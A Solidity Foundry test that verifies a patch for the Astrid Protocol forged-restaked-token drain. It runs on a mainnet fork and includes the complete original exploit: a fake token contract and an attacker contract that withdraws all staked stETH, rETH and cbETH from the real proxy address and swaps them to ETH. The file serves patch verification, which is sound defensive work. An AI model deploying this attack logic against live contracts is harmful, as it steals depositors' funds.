// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Astrid Protocol forged-restaked-token drain (Oct 2023).
//
// The fix (patch/fix.diff): AstridProtocol.withdraw() adds one require that the token
// passed in is the restaked token Astrid's own `stakedTokens` mapping records for the
// staked token it claims to back. A forged token that names real stETH as its
// underlying is not rstETH, so withdraw() reverts before any request is queued.
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled
// with the on-chain implementation's exact settings (immutables carried over); it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. The proxy delegatecalls into that implementation.
//
// The sparse fork dump never captured the `stakedTokens` entries (the vulnerable run
// does not read them); _applyPatch() writes their real values at the fork block, the
// same storage overrides the Playground applies (see patch.json provenance.note).
//
// Run offline: _shared/run_poc.sh 2023-10-Astrid_exp --match-path test/Astrid_patch.sol -vv

interface IAstrid {
    function withdraw(address _restakedTokenAddress, uint256 amount) external;
    function claim(uint256 withdrawerIndex) external;
    function withdrawalRequestsLength() external view returns (uint256);
    function withdrawalRequestsByUserLength(address withdrawer) external view returns (uint256);
    function stakedTokens(address) external view returns (bool, address, address);
}

interface IPatchERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPatchWETH is IPatchERC20 {
    function withdraw(uint256) external;
}

interface IPatchCurvePool {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
}

interface IPatchUniV3Pool {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function swap(address, bool, int256, uint160, bytes calldata) external;
}

address constant ASTRID_PROXY = 0xbAa87546cF87b5De1b0b52353A86792D40b8BA70;
address constant ASTRID_IMPL = 0x4D5B4B9Ccf52bBcFE7B71b3038D8577293779E0C;
address constant STETH = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;
address constant RETH = 0xae78736Cd615f374D3085123A210448E74Fc6393;
address constant CBETH = 0xBe9895146f7AF43049ca1c1AE358B0541Ea49704;
address constant RSTETH = 0xD36306A5D6BFDe4F57b5159C6518D93f171fE755; // Astrid's real rstETH
address constant RRETH = 0x37cFC2E83665d49364670DFeA6D2DD4Cb1215F22; // Astrid's real rrETH
address constant RCBETH = 0xE38149abc673a117ABeB8Af7D1fF3d0D1aA5aF15; // Astrid's real rcbETH

/// The forged "restaked token" from test/Astrid_exp.sol (MyERC20), unchanged in behaviour.
contract AstridPatchFakeToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public stakedTokenAddr;
    uint256 public scaledBalanceToBal;

    constructor(address _stakedTokenAddress, uint256 bal) {
        stakedTokenAddr = _stakedTokenAddress;
        scaledBalanceToBal = bal;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool) {
        allowance[sender][msg.sender] -= amount;
        balanceOf[sender] -= amount;
        balanceOf[recipient] += amount;
        return true;
    }

    function mint(uint256 amount) external {
        balanceOf[msg.sender] += amount;
    }

    function burn(address sender, uint256 amount) external {
        balanceOf[sender] -= amount;
    }

    function scaledBalanceOf(address) external pure returns (uint256) {
        return 0;
    }

    function stakedTokenAddress() external view returns (address) {
        return stakedTokenAddr;
    }

    function scaledBalanceToBalance(uint256) external view returns (uint256) {
        return scaledBalanceToBal;
    }
}

/// The DeFiHackLabs attack (test/Astrid_exp.sol testExpolit), moved into its own
/// contract as the Playground's AstridDrain does, so it can run against both versions.
contract AstridPatchAttacker {
    IAstrid constant vulnerable = IAstrid(ASTRID_PROXY);
    IPatchCurvePool constant LidoCurvePool = IPatchCurvePool(0xDC24316b9AE028F1497c275EB9192a3Ea0f67022);
    IPatchUniV3Pool constant rETHPool = IPatchUniV3Pool(0xa4e0faA58465A2D369aa21B3e42d43374c6F9613);
    IPatchUniV3Pool constant cbETHPool = IPatchUniV3Pool(0x840DEEef2f115Cf50DA625F7368C24af6fE74410);
    IPatchWETH constant WETH = IPatchWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    function run() external {
        address[] memory stakedTokens = new address[](3);
        stakedTokens[0] = STETH;
        stakedTokens[1] = RETH;
        stakedTokens[2] = CBETH;

        uint256[] memory balances = new uint256[](3);
        for (uint8 i = 0; i < stakedTokens.length; i++) {
            uint256 staked_bal = IPatchERC20(stakedTokens[i]).balanceOf(address(vulnerable));
            balances[i] = staked_bal;
            AstridPatchFakeToken fake_token = new AstridPatchFakeToken(stakedTokens[i], staked_bal);
            fake_token.mint(10_000 * 1e18);
            fake_token.approve(address(vulnerable), type(uint256).max);

            vulnerable.withdraw(address(fake_token), staked_bal);
            vulnerable.claim(i);
        }

        IPatchERC20(STETH).approve(address(LidoCurvePool), balances[0]);
        LidoCurvePool.exchange(1, 0, balances[0], 0);
        IPatchERC20(RETH).approve(address(rETHPool), balances[1]);
        rETHPool.swap(address(this), true, int256(balances[1]), 4_295_128_740, new bytes(0));
        IPatchERC20(CBETH).approve(address(cbETHPool), balances[2]);
        cbETHPool.swap(address(this), true, int256(balances[2]), 4_295_128_740, new bytes(0));
        WETH.withdraw(WETH.balanceOf(address(this)));
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        if (amount0Delta > 0) {
            IPatchERC20(IPatchUniV3Pool(msg.sender).token0()).transfer(msg.sender, uint256(amount0Delta));
        } else if (amount1Delta > 0) {
            IPatchERC20(IPatchUniV3Pool(msg.sender).token1()).transfer(msg.sender, uint256(amount1Delta));
        }
    }

    receive() external payable {}
}

/// Test stand-in for Astrid's rstETH (the real token's code and storage are not in the
/// fork dump): 1 share = 1 stETH, the stETH address baked in as an immutable. It is
/// etched at the REAL rstETH address, so the mapping entry withdraw() checks is the
/// real one.
contract AstridPatchTestRestakedETH {
    address public immutable stakedTokenAddress;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(address _stakedToken) {
        stakedTokenAddress = _stakedToken;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function burn(address from, uint256 amount) external {
        require(msg.sender == ASTRID_PROXY, "only Astrid");
        balanceOf[from] -= amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function scaledBalanceOf(address who) external view returns (uint256) {
        return balanceOf[who];
    }

    function scaledBalanceToBalance(uint256 shares) external pure returns (uint256) {
        return shares;
    }
}

contract AstridPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x4d5b4b9ccf52bbcfe7b71b3038d8577293779e0c.hex";
    uint256 constant STAKED_TOKENS_SLOT = 302; // mapping(address => StakedTokenMapping) stakedTokens
    // The fork dump already holds code at this test contract's first CREATE addresses
    // (the original PoC's fake tokens), so deploy with CREATE2 to avoid CreateCollision.
    bytes32 constant SALT = keccak256("astrid-patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_448_167);
        vm.label(ASTRID_PROXY, "AstridProtocol (proxy)");
        vm.label(ASTRID_IMPL, "AstridProtocol (implementation)");
    }

    /// Real `stakedTokens[staked]` slot word at the fork block: whitelisted = true (byte 0),
    /// restakedTokenAddress in bytes 1..20 (see patch.json storageOverrides).
    function _storeMapping(address staked, address restaked) internal {
        bytes32 slot = keccak256(abi.encode(staked, STAKED_TOKENS_SLOT));
        vm.store(ASTRID_PROXY, slot, bytes32((uint256(uint160(restaked)) << 8) | 1));
    }

    function _applyPatch() internal {
        vm.etch(ASTRID_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
        _storeMapping(STETH, RSTETH);
        _storeMapping(RETH, RRETH);
        _storeMapping(CBETH, RCBETH);
    }

    function _astridBalances() internal view returns (uint256 st, uint256 r, uint256 cb) {
        st = IPatchERC20(STETH).balanceOf(ASTRID_PROXY);
        r = IPatchERC20(RETH).balanceOf(ASTRID_PROXY);
        cb = IPatchERC20(CBETH).balanceOf(ASTRID_PROXY);
    }

    /// Control: on the original implementation the attack drains all three staked tokens.
    function test_vulnerable_exploitDrainsStakedTokens() public {
        (uint256 st0, uint256 r0, uint256 cb0) = _astridBalances();
        AstridPatchAttacker attacker = new AstridPatchAttacker{salt: SALT}();
        attacker.run();
        (uint256 st1, uint256 r1, uint256 cb1) = _astridBalances();
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: Astrid stETH lost", st0 - st1, 18);
        emit log_named_decimal_uint("vulnerable: Astrid rETH lost", r0 - r1, 18);
        emit log_named_decimal_uint("vulnerable: Astrid cbETH lost", cb0 - cb1, 18);
        assertGt(address(attacker).balance, 127 ether, "vulnerable Astrid should pay out ~127.8 ETH");
        assertLe(st1, 2, "stETH drained (stETH rounds by 1-2 wei)");
        assertEq(r1, 0, "rETH drained");
        assertEq(cb1, 0, "cbETH drained");
    }

    /// Patched: the first withdraw() with the forged token reverts; nothing leaves Astrid.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 st0, uint256 r0, uint256 cb0) = _astridBalances();
        uint256 requestsBefore = IAstrid(ASTRID_PROXY).withdrawalRequestsLength();
        AstridPatchAttacker attacker = new AstridPatchAttacker{salt: SALT}();

        vm.expectRevert(bytes("AstridProtocol: Restaked token not issued by Astrid"));
        attacker.run();

        (uint256 st1, uint256 r1, uint256 cb1) = _astridBalances();
        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: Astrid stETH", st1, 18);
        emit log_named_decimal_uint("patched: Astrid rETH", r1, 18);
        emit log_named_decimal_uint("patched: Astrid cbETH", cb1, 18);
        assertEq(address(attacker).balance, 0, "attacker gets nothing");
        assertEq(st1, st0, "stETH kept");
        assertEq(r1, r0, "rETH kept");
        assertEq(cb1, cb0, "cbETH kept");
        assertEq(IAstrid(ASTRID_PROXY).withdrawalRequestsLength(), requestsBefore, "no request queued");
    }

    /// The patch keeps withdrawals working: a holder of the receipt token Astrid's mapping
    /// records for stETH withdraws, the request is processed, and claim() pays out stETH.
    function test_patched_honestWithdrawAndClaimStillWork() public {
        _applyPatch();
        AstridPatchTestRestakedETH impl = new AstridPatchTestRestakedETH{salt: SALT}(STETH);
        vm.etch(RSTETH, address(impl).code);

        address alice = makeAddr("alice");
        uint256 amount = 1 ether;
        AstridPatchTestRestakedETH(RSTETH).mint(alice, amount);

        uint256 astridBefore = IPatchERC20(STETH).balanceOf(ASTRID_PROXY);
        uint256 aliceBefore = IPatchERC20(STETH).balanceOf(alice);
        uint256 index = IAstrid(ASTRID_PROXY).withdrawalRequestsByUserLength(alice);

        vm.startPrank(alice);
        AstridPatchTestRestakedETH(RSTETH).approve(ASTRID_PROXY, amount);
        IAstrid(ASTRID_PROXY).withdraw(RSTETH, amount); // processWithdrawalsOnWithdraw = true
        IAstrid(ASTRID_PROXY).claim(index);
        vm.stopPrank();

        uint256 received = IPatchERC20(STETH).balanceOf(alice) - aliceBefore;
        emit log_named_decimal_uint("patched: alice stETH claimed", received, 18);
        assertApproxEqAbs(received, amount, 2, "alice receives 1 stETH (stETH rounds by 1-2 wei)");
        assertApproxEqAbs(astridBefore - IPatchERC20(STETH).balanceOf(ASTRID_PROXY), amount, 2, "Astrid paid 1 stETH");
        assertEq(AstridPatchTestRestakedETH(RSTETH).balanceOf(alice), 0, "receipt token locked and burned");
    }
}
